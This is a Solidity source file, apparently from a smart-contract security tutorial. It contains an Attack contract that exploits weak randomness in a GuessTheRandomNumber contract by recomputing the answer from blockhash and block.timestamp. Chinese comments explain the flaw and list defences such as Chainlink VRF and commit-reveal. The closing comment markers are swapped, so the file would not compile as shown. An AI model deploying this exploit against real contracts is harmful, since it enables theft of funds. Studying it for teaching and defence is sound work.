// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable.sol";

contract Attack {
    receive() external payable { }

    function attack(GuessTheRandomNumber guessTheRandomNumber) public {
        uint256 answer = uint256(
            keccak256(
                abi.encodePacked(blockhash(block.number - 1), block.timestamp)
            )
        );

        guessTheRandomNumber.guess(answer);
    }

    // 检查余额的函数
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
/*
为什么这是漏洞？
    区块链数据是公开的：blockhash和block.timestamp任何人都可以读取
    确定性计算：在同一个区块内，这些值对所有人都是相同的
    可预测性：攻击者可以在交易中复制完全相同的计算逻辑

为什么攻击能成功？
    区块数据一致性：攻击交易和随机数计算发生在同一个区块中
    算法透明：游戏合约的随机数生成逻辑完全公开在区块链上
    无成本复制：攻击者可以免费复制完全相同的计算过程
*/

*/ 
预防措施
    不要使用 blockhash 和 block.timestamp 作为随机性来源
    对高价值随机数使用 Chainlink VRF 等可验证随机数方案。
    对需要链上随机数的协议，认真设计提交-揭示（Commit-Reveal）机制。
    不要把 block.prevrandao 当作完全不可操纵的随机数来源。
/*

